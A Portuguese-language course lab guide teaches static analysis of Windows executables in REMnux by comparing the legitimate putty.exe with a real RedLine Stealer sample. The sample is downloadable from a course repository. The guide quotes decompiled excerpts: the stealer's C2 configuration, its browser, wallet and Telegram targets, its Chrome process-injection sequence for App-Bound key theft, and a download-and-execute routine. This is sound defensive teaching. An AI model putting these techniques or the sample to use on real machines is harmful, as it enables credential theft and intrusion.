# Guia prático · análise guiada de um executável (putty.exe)

Roteiro para executar junto com a aula, com a tela dividida, slides de um lado, este guia e o terminal do outro.
Usamos um arquivo **legítimo** (o PuTTY, baixado do site oficial) para treinar o método sem risco. Ninguém executa nada:
toda a análise é estática, no laboratório REMnux montado na Aula 02 ([lab-remnux.md](../aula-02/lab/lab-remnux.md)).

**Tempo:** cerca de 40 minutos. **Onde:** VM REMnux. **O que entregar:** a ficha da amostra (modelo no fim).

**Lado a lado com um infostealer real.** Em cada etapa, depois de rodar o comando no `putty.exe`, rode o mesmo comando
no `redline.exe`, uma amostra real do RedLine Stealer que fica na mesma pasta (ver o fim da etapa 1). Os quadros
**Lado a lado** mostram o que muda. A amostra é um executável de Windows, e dentro do REMnux (Linux) ele é só um
arquivo inerte. Mesmo assim, não tente executá-lo e volte ao snapshot **Limpa** ao terminar.

O método tem quatro etapas, e cada uma termina num *checkpoint*, uma pergunta que decide se vale continuar:

| Etapa | Pergunta |
|---|---|
| 1. Aquisição e cadeia de custódia | O arquivo que analiso é exatamente o que coletei? |
| 2. Triagem | Existe algo suspeito o bastante para gastar mais tempo? |
| 3. Análise estática básica | O que o arquivo diz sobre si mesmo? |
| 4. Inteligência | O que o mundo já sabe sobre ele? |

---

## 0. Aquecimento com hash, tipo, strings e entropia

Antes do executável, os quatro conceitos num arquivo de texto qualquer.

```bash
cd ~/Desktop
nano teste.txt            # escreva a palavra teste, salve com Ctrl+O e saia com Ctrl+X
sha256sum teste.txt       # impressão digital forte (64 caracteres)
md5sum teste.txt          # impressão digital curta e antiga, ainda usada nas buscas
```

Abra o arquivo de novo, troque uma letra (`Teste`) e recalcule o `sha256sum`. O hash muda por completo. Hash igual
significa o mesmo arquivo, em qualquer lugar do mundo.

```bash
file teste.txt            # teste.txt: ASCII text
mv teste.txt teste        # tira a extensão
file teste                # continua ASCII text, o tipo vem do conteúdo, não do nome
strings teste             # mostra as sequências de caracteres legíveis
```

**Entropia** mede o quão aleatórios são os bytes, de 0 a 8. Texto e código ficam entre 4 e 6, e dados comprimidos ou
criptografados, perto de 8. No Detect It Easy (abra o DIE gráfico no REMnux, carregue o arquivo e clique em
**Entropy**), o arquivo `teste` dá cerca de **1,9: not packed**.

---

## 1. Aquisição e cadeia de custódia

```bash
mkdir -p ~/Desktop/lab/putty
cd ~/Desktop/lab/putty
curl -LO https://the.earth.li/~sgtatham/putty/latest/w64/putty.exe
ls
```

Calcule os hashes **assim que o arquivo chegar** e anote na ficha:

```bash
sha256sum putty.exe
md5sum putty.exe
```

Descubra o tipo real e os metadados:

```bash
file putty.exe      # PE32+ executable (GUI) x86-64, for MS Windows, 10 sections
stat putty.exe      # tamanho em bytes e as datas do arquivo no disco
exiftool putty.exe  # metadados gravados dentro do arquivo
```

| Comando | O que observar |
|---|---|
| `file` | **PE32+** = executável Windows de 64 bits (PE32 seria 32 bits). **GUI** = programa com janela. Número de seções |
| `stat` | **Modify** (conteúdo), **Change** (metadados), **Access** (último acesso), **Birth** (criação naquele disco). Se o acesso é depois da coleta, o arquivo foi aberto |
| `exiftool` | **Time Stamp** (data de compilação), **Entry Point**, versão do produto. São pistas **forjáveis** e nunca provam nada sozinhas |

> Os valores mudam a cada nova versão do PuTTY. Em 13/11/2026, a versão 0.85 tinha SHA-256
> `d01fdb5aae8f112526040a39b0bfb9e27d813003178645e65f8d1cfdb2a26c87`.

**Checkpoint 1.** Executável Windows de 64 bits com janela, que declara ser o PuTTY de Simon Tatham, hashes
registrados. Nenhum indício de malware, então siga para a triagem.

### Baixe a amostra de comparação (RedLine)

Ainda na pasta `~/Desktop/lab/putty`, baixe o zip do repositório do curso, extraia com a senha `infected` e confira o
hash:

```bash
cd ~/Desktop/lab/putty
curl -LO https://github.com/luizpsalomao/credenciais-infostealers-wb-2026/raw/main/aula-03/amostras/redline.exe_f7856dc0.zip
7z x redline.exe_f7856dc0.zip -pinfected
mv f7856dc0*.exe redline.exe
sha256sum redline.exe    # tem de dar f7856dc0d9a74e8bccfc47b55b24fe170f568b87feb7a8cb9c54fd81eee0f68d
```

Se preferir, baixe pelo navegador do REMnux em
[aula-03/amostras/redline.exe_f7856dc0.zip](https://github.com/luizpsalomao/credenciais-infostealers-wb-2026/raw/main/aula-03/amostras/redline.exe_f7856dc0.zip). Detalhes da amostra no
[LEIA-ME das amostras](amostras/LEIA-ME.md).

> **Lado a lado · etapa 1.** Rode `file`, `stat` e `exiftool` no `redline.exe`.
>
> | Comando | putty.exe | redline.exe |
> |---|---|---|
> | `file` | `PE32+ executable (GUI) x86-64, for MS Windows, 10 sections` | `PE32+ executable (GUI) x86-64 Mono/.Net assembly, for MS Windows, 2 sections`. Também é um programa de 64 bits com janela, mas feito em **.NET** |
> | `exiftool`, versão do produto | Diz ser o PuTTY, de Simon Tatham | Diz ser da **Microsoft**, "Host Process for Windows Services", `RuntimeHost.exe` |
> | `exiftool`, **Time Stamp** | Data plausível | **2045:04:07**, uma data no futuro, forjada |
>
> Nada disso prova sozinho que é malware, mas já há uma contradição para guardar. Um programa da Microsoft numa pasta
> qualquer, com data de compilação no futuro.

---

## 2. Triagem

### Detect It Easy

```bash
diec putty.exe                    # compilador e ferramenta de assinatura
diec --heuristicscan putty.exe    # acrescenta suspeitas por heurística
diec --entropy putty.exe          # entropia total e por seção
```

- O `--heuristicscan` pode mostrar **Packer: Generic**. É uma suspeita a confirmar, não uma conclusão.
- No `--entropy`, veja **onde** está a entropia alta. No PuTTY, está só no **.rsrc** (ícones e recursos) e no
  **overlay** (a assinatura anexada ao fim do arquivo). O código (**.text**) fica normal, em torno de 6,4.
- Na prática, seção de código acima de **7,2** e quase sem strings é sinal forte de empacotamento.

### Seções

```bash
objdump -h putty.exe
```

Se o `objdump` responder `file format not recognized` ou não listar as seções, use o `readpe`, que lê o mesmo cabeçalho.

```bash
readpe -S putty.exe | grep -E "Name:|CNT_CODE"
```

No `readpe`, cada seção aparece como uma linha `Name:`, e a de código vem seguida de `IMAGE_SCN_CNT_CODE`. Sem o
`grep`, ele mostra todos os detalhes de cada seção (tamanho, endereço e permissões). Use `| less` para rolar.

Só o `.text` deve estar marcado como **CODE**. Nomes padrão do compilador da Microsoft (`.text`, `.rdata`, `.data`,
`.pdata`, `.rsrc`, `.reloc`) não são suspeitos, mas nomes estranhos (`UPX0`, `.vmp0`, aleatórios) merecem atenção.

### Importações

```bash
pedump --imports putty.exe | less    # q para sair
```

As importações mostram quais funções do Windows o programa pode usar. No PuTTY aparecem muitas da `GDI32.dll`
(desenhar janelas e texto), coerentes com um programa gráfico. O aviso `[?] can't find file_offset` é do pedump e não
interrompe a listagem.

### Assinatura digital

Se o osslsigncode não estiver instalado, rode `sudo apt update && sudo apt install -y osslsigncode`.

```bash
# Quem assinou?
osslsigncode verify -in putty.exe 2>&1 | grep -A 5 "Signer's certificate:" | head -n 6
# A assinatura é válida?
osslsigncode verify -in putty.exe 2>&1 | grep "^Signature verification:" | sort -u
```

Anote na ficha o **Subject** (quem assinou), o **Issuer** (a autoridade certificadora) e o **Serial** do certificado.
O serial será o ponto de partida do [pivô pelo certificado](pivo-certificado.md).

Para ver o mesmo certificado por dentro do arquivo, abra o **pe-tree** (no REMnux, `pe-tree putty.exe`) e expanda
`SECURITY_DIRECTORY`.

> Assinatura válida **não** é atestado de inocência. Certificados são roubados, obtidos com fraude ou usados para
> assinar malware. Em CTI, o certificado é um artefato que liga amostras da mesma campanha.

**Checkpoint 2.** A suspeita de packer veio de uma heurística, a entropia alta está só nos ícones e na assinatura,
seções e importações são coerentes e a assinatura é válida e do autor. A hipótese mais forte é o PuTTY legítimo.

> **Lado a lado · etapa 2.** Rode `diec`, `objdump -h` (ou `readpe -S`), `pedump --imports` e `osslsigncode verify` no `redline.exe`.
>
> | Comando | putty.exe | redline.exe |
> |---|---|---|
> | `diec` | Compilador C/C++ da Microsoft | `Library: .NET Framework(v4.6.2, CLR v4.0.30319)` |
> | `diec --heuristicscan` | Pode mostrar `Packer: Generic` | `(Heur)Protection: Obfuscation`, o código foi embaralhado de propósito para dificultar a leitura |
> | `diec --entropy` | `.text` em torno de 6,4 | `.text` em **6,57**, que o DIE já marca como *packed*. Ainda abaixo de 7,2, e a etapa 3 mostra o porquê |
> | `objdump -h` ou `readpe -S` | 10 seções com nomes padrão | Só **2**, `.text` e `.rsrc`, o normal de um programa .NET |
> | `pedump --imports` | Muitas funções da `GDI32.dll` e de outras DLLs | **Nenhuma**. Programas .NET de 64 bits não importam funções do Windows diretamente, é o *runtime* .NET que faz isso |
> | `osslsigncode verify` | Assinado por Simon Tatham, assinatura válida | **`No signature found`** |
>
> Aqui a contradição da etapa 1 fica forte. O arquivo diz ser da Microsoft, mas **não tem assinatura nenhuma**. Os
> programas da Microsoft são assinados. A hipótese de arquivo legítimo cai.

---

## 3. Análise estática básica com strings

```bash
strings -a putty.exe -n 5 | grep -i http
floss putty.exe | less          # opcional, recupera também strings montadas em execução (demora mais)
```

No PuTTY aparecem o site do autor e as URLs da cadeia do certificado (Sectigo, USERTrust). Num malware, procure
URLs, IPs, domínios, caminhos de arquivo, comandos e nomes de navegadores ou carteiras.

**Checkpoint 3.** Strings compatíveis com o que o arquivo declara ser.

> **Lado a lado · etapa 3.** No `redline.exe`, o mesmo comando quase não mostra nada.
>
> ```bash
> strings -a redline.exe -n 5 | grep -i http
> ```
>
> Aparecem só nomes de classes (`HttpWebRequest`, `HttpWebResponse`) e uma linha enorme que começa com `H4sI`. Esse
> começo é a marca de um arquivo **gzip escrito em Base64**, ou seja, conteúdo compactado e escondido dentro do
> programa. É ele que sobe a entropia do `.text`.
>
> Programas .NET guardam os textos do programador em **UTF-16** (dois bytes por letra), que o `strings` normal não lê.
> Use a opção `-el`:
>
> ```bash
> strings -el redline.exe | less    # q para sair
> strings -el redline.exe | grep -iE "wallet|login data|cookies|tdata|leveldb|filezilla|vpn|steam|ip\.sb"
> ```
>
> Agora o arquivo se revela. Aparecem o caminho dos dados do Chrome (`%USERPROFILE%\AppData\Local\Google\Chrome\User
> Data`, `Login Data`, `Cookies`), cerca de 20 extensões de carteira de criptomoeda (`...|YoroiWallet`, `...|RoninWallet`,
> `...|Coin98Wallet`), `wallet.dat`, a sessão do Telegram (`Telegram Desktop\tdata`), o Discord
> (`discord\Local Storage\leveldb`), o FileZilla (`sitemanager.xml`), VPNs (NordVPN, ProtonVPN, OpenVPN), o Steam e
> `https://api.ip.sb/ip`, um serviço que devolve o IP público da vítima. Nada disso combina com um "Host Process for
> Windows Services". É a lista de compras de um infostealer.
>
> Aparecem também textos soltos que o `strings` não explica, como `127.0.0.1:1912`, `net.tcp://` e caminhos
> `C:\Users\artem\...`. O bônus logo abaixo mostra o que são.

---

## Bônus · análise estática avançada do RedLine (opcional)

Até aqui, toda a análise foi **estática básica**, ou seja, olhar o arquivo por fora (tipo, metadados, assinatura,
textos) sem executá-lo. Este bônus dá um passo na **estática avançada**, que é ler o código do programa. O objetivo
continua sendo o da aula, achar **capacidades** e **indicadores** (IOCs), e não entender cada linha do malware.

### Por que dá para ler o código do RedLine e não o do PuTTY

| | putty.exe | redline.exe |
|---|---|---|
| Linguagem | C | C#, na plataforma .NET |
| O que o compilador gera | Código de máquina, instruções do processador. Os nomes de funções e variáveis se perdem | **IL** (linguagem intermediária) mais **metadados**, que guardam os nomes das classes, dos métodos e os textos |
| Como ler | Desmontando em assembly, com Ghidra ou IDA. Trabalhoso e fora do escopo do curso | Com um **decompilador**, que devolve um código C# quase igual ao original |

Duas pistas da triagem dizem que o caminho está aberto. O `file` e o `diec` mostraram que o arquivo é **.NET**, e a
entropia do `.text` (6,57) mostrou que o código **não está cifrado**. A ofuscação detectada pelo DIE só trocou nomes
(`Entity1`, `Id2`...), sem esconder a lógica. Se o código estivesse cifrado (entropia perto de 8), seria preciso
desempacotar antes, e isso fica para a sandbox.

A ferramenta é o **`ilspycmd`**, a versão de terminal do ILSpy, que já vem no REMnux. Ela só **lê** o arquivo, como o
`strings`. Nada é executado.

### Passo 1 · Descompile

```bash
cd ~/Desktop/lab/putty
ilspycmd putty.exe 2>&1 | head -1          # no PuTTY ele recusa
ilspycmd -p -o redline_src redline.exe     # no RedLine ele gera o código
```

No PuTTY, a resposta é `PE file does not contain any managed metadata`, ou seja, o arquivo não tem metadados .NET e
o ILSpy não serve para ele. No RedLine, `-p` pede um projeto completo e `-o redline_src` escolhe a pasta onde ele é
salvo. Veja o que foi gerado.

```bash
find redline_src -type f | sed 's/.*\.//' | sort | uniq -c
```

```text
     96 cs
      1 csproj
      1 ico
      1 txt
```

São **96 arquivos `.cs`**, um por classe, o `.csproj` (a descrição do projeto), o ícone e **um `.txt`**, um arquivo que
estava embutido dentro do executável. Guarde esse `.txt`.

### Achado 1 · o que ele sabe fazer

Cada classe virou um arquivo com o nome dela, e os nomes que a ofuscação não trocou funcionam como um sumário.

```bash
ls redline_src | grep -iE "wallet|discord|vpn|telegram|chrome|update|systeminfo|sender"
```

Aparecem `AllWallets`, `Discord`, `OpenVPN`, `TelegramSessionParser` e `SystemInfoHelper` (roubo e coleta de dados da
máquina), `ChromeAppBoundDecryptor` (um módulo só para o Chrome), `DownloadUpdate` e `DownloadAndExecuteUpdate`
(baixar e abrir arquivos) e `FullInfoSender`, `PartsSender` e `SecureWebSender` (envio do que foi roubado).

**O que isso acrescenta.** O `strings -a` também mostra esses nomes, mas soltos entre cerca de 2 mil linhas e sem
dizer o que fazem. Uma sandbox mostra só o que a amostra fez nos minutos em que rodou, na máquina dela. Se não havia
Telegram ou carteira instalados, esses módulos não aparecem no relatório. O código mostra tudo o que o malware sabe
fazer.

### Achado 2 · a configuração

```bash
grep -nE "IP = |ID = |Key = " redline_src/Arguments.cs
grep -n "net.tcp" redline_src/ConnectionProvider.cs | cut -c1-120
```

```text
20:		IP = "127.0.0.1:1912";
21:		ID = "test";
23:		Key = "";
```

A classe `Arguments` é a **configuração** que o criminoso preenche ao gerar o executável. **IP** é o servidor que
recebe os dados roubados (o C2), **ID** identifica a campanha e **Key** é a chave que cifra o IP. O `127.0.0.1:1912`
que o `strings -el` mostrava solto ganha nome e função.

Nesta amostra, o IP é **127.0.0.1**, a própria máquina, e o ID é **test**. É um **build de teste**, que entregaria os
dados ao próprio computador. Por isso uma sandbox não mostraria nenhum C2 externo, e não há infraestrutura para
bloquear. A chave vazia explica por que o IP está em texto puro (em builds reais ele vem cifrado). Os caminhos
`C:\Users\artem\...` vistos no `strings` são logs de depuração do programa, outro sinal de teste. O nome de usuário de
quem compilou é uma pista, não uma atribuição. A segunda linha mostra que o envio usa **net.tcp**, o canal típico do
RedLine.

### Achado 3 · a DLL escondida

O `.txt` embutido é o `H4sI` que o `strings` mostrou na etapa 3. Dá para tirá-lo de dentro.

```bash
head -c 40 redline_src/dll_b64.txt; echo                           # começa com H4sI
base64 -d redline_src/dll_b64.txt | gunzip > dll_escondida.bin     # desfaz o Base64 e descompacta
file dll_escondida.bin
sha256sum dll_escondida.bin
```

```text
dll_escondida.bin: PE32+ executable (DLL) (GUI) x86-64, for MS Windows, 6 sections
9ac0f1863b43f2329c040bd084029a9ca63b7e6ef3aca16186b1b30627b8c0fe  dll_escondida.bin
```

Dentro do RedLine há uma **DLL de Windows** de 64 bits. O hash dela **não constava no MalwareBazaar** em 09/12/2026. É
um IOC que nenhum comando anterior mostraria, porque a DLL só existe compactada, e que a sandbox só veria se o malware
chegasse a usá-la. Anote o hash na ficha. A DLL é tão inerte no REMnux quanto o `redline.exe`.

**Para que ela serve.** Desde julho de 2024 (Chrome 127), a chave que protege os cookies do Chrome fica presa ao
próprio navegador (*App-Bound Encryption*), e um programa de fora não consegue mais pedi-la ao Windows. A classe
`ChromeAppBoundDecryptor` contorna isso.

```bash
grep -nE "app_bound_encrypted_key|CREATE_SUSPENDED|WriteProcessMemory\(lp|CreateRemoteThread\(lp" \
  redline_src/ChromeAppBoundDecryptor.cs | cut -c1-110
```

As linhas mostram a sequência. O RedLine lê a `app_bound_encrypted_key` no arquivo `Local State` do navegador, abre o
`chrome.exe` (ou o Edge, ou o Brave) **suspenso** (`CREATE_SUSPENDED`), escreve a DLL escondida dentro dele
(`WriteProcessMemory`) e a põe para rodar (`CreateRemoteThread`). De dentro do navegador, a DLL obtém a chave, e os
cookies voltam a ser legíveis. É também a resposta para o `pedump` vazio da etapa 2, porque as funções do Windows que
ele usa estão declaradas aqui, no código.

### Achado 4 · baixa e executa outro programa

```bash
grep -nE "DownloadFile|Process.Start" redline_src/DownloadAndExecuteUpdate.cs
```

```text
18:			new WebClient().DownloadFile(array[0], Environment.ExpandEnvironmentVariables(array[1]));
19:			System.Diagnostics.Process.Start(new ProcessStartInfo
```

`DownloadFile` baixa um arquivo de um endereço enviado pelo operador, e `Process.Start` o executa. O stealer vira
**porta de entrada** para outro malware, e esse acesso pode ser revendido. Numa sandbox isso dificilmente aparece,
porque depende de o servidor do criminoso mandar a tarefa durante a análise.

### O que só o código mostrou

| O quê | strings | sandbox | código (ilspycmd) |
|---|---|---|---|
| Capacidades | nomes soltos entre cerca de 2 mil linhas | só o que rodou, na máquina dela | cada módulo, com o seu código |
| Configuração | `127.0.0.1:1912` sem contexto | nenhum C2 externo, sem explicação | campo IP, ID `test`, build de teste |
| DLL escondida | só o início, `H4sI...` | só se o malware chegar a usá-la | a DLL extraída e o hash novo |
| Injeção no Chrome | nomes de funções, sem ordem | só se houver Chrome na máquina | a sequência e o motivo |
| Baixar e executar | o nome da classe | só com ordem do operador | `DownloadFile` e `Process.Start` |

Ler o código não substitui a sandbox nem a inteligência, **completa** as duas. Vale a pena quando o arquivo é **.NET** e
**não está cifrado**. Fora disso, fique na sandbox e na inteligência.

Ao terminar, apague a pasta `redline_src` e o `dll_escondida.bin`, ou volte ao snapshot **Limpa**.

---

## 4. Inteligência

Pesquise o **SHA-256** (nunca envie o arquivo antes de pesquisar):

| Serviço | Onde | O que olhar |
|---|---|---|
| VirusTotal | https://www.virustotal.com, busca pelo hash | Aba **Detection** (quantos detectam), **Details** (assinatura, datas), **Behavior** (sandboxes) |
| Triage | https://tria.ge, aba **Reports**, busca `sha256:<hash>` | Nota de 0 a 10, família, comportamento, configuração extraída |
| Filescan | https://www.filescan.io, aba **Threat Hunting** | Veredito e indicadores |

Ou tudo de uma vez pelo terminal, com o script do guia [amostras-e-sandboxes.md](amostras-e-sandboxes.md):

```bash
python3 sandbox_api.py consultar <sha256>
```

**Conclusão esperada.** Binário legítimo, sem suspeitas. O valor do exercício está no método, e cada etapa responde a
uma pergunta, e só se avança quando a anterior não resolve.

> **Lado a lado · etapa 4.** Pesquise o SHA-256 do `redline.exe`
> (`f7856dc0d9a74e8bccfc47b55b24fe170f568b87feb7a8cb9c54fd81eee0f68d`). No MalwareBazaar ele aparece como
> **RedLineStealer**, visto pela primeira vez em 19/10/2026. O Triage dá nota **10** e família **redline**, e a
> ReversingLabs o classifica como **Metastealer**, um derivado do RedLine. A inteligência confirma o que as etapas 1 a 3
> já tinham mostrado.
>
> Ao terminar, apague o `redline.exe` e o zip, ou volte ao snapshot **Limpa**.

---

## Modelo de ficha da amostra

```text
Arquivo:            putty.exe
Origem / data:      https://the.earth.li/~sgtatham/putty/latest/w64/putty.exe  ·  dd/mm/aaaa hh:mm
SHA-256:
MD5:
Tipo (file):
Tamanho (stat):
Compilação (exiftool):
Assinatura:         Subject / Issuer / Serial / válida?
Entropia:           total / seções acima de 7,2
Imports relevantes:
Strings relevantes:
Inteligência:       VirusTotal x/y · Triage nota · família
Conclusão (com grau de confiança):
```
